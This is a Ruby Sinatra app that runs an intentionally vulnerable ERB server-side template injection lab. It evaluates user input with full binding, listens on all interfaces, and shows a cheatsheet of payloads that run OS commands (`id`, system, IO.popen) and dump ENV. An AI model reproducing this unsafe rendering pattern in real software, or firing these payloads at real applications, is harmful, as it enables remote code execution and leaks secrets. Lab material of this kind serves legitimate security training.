require 'erb'
require 'sinatra'

set :port, 8080
set :bind, '0.0.0.0'

TITLE = 'SSTI Lab — ERB (Ruby / Sinatra)'
CHEATSHEET = <<~TEXT
  Probe:   <%= 7*7 %>  -> 49
  Execute: <%= `id` %>
           <%= system("id") %>
           <%= IO.popen("id").read %>
  Globals: <%= ENV.inspect %>
  Class:   <%= self.class %>
TEXT

def esc(s)
  (s || '').gsub('&', '&amp;').gsub('<', '&lt;').gsub('>', '&gt;').gsub('"', '&quot;')
end

def page(payload, result_block)
  <<~HTML
    <!DOCTYPE html>
    <html><head><title>#{TITLE}</title></head><body>
    <h1>#{TITLE}</h1>
    <form method="POST" action="/">
      <textarea name="payload" rows="6" cols="80">#{esc(payload)}</textarea><br><br>
      <input type="submit" value="Render">
    </form>
    #{result_block}
    <hr><h2>Cheatsheet</h2><pre>#{esc(CHEATSHEET)}</pre>
    </body></html>
  HTML
end

get '/' do
  page('<%= 7*7 %>', '')
end

post '/' do
  payload = params[:payload] || ''
  begin
    result = ERB.new(payload).result(binding)
    block = "<h2>Result</h2><pre>#{esc(result)}</pre>"
  rescue => e
    block = "<h2>Error</h2><pre>#{esc(e.message)}</pre>"
  end
  page(payload, block)
end
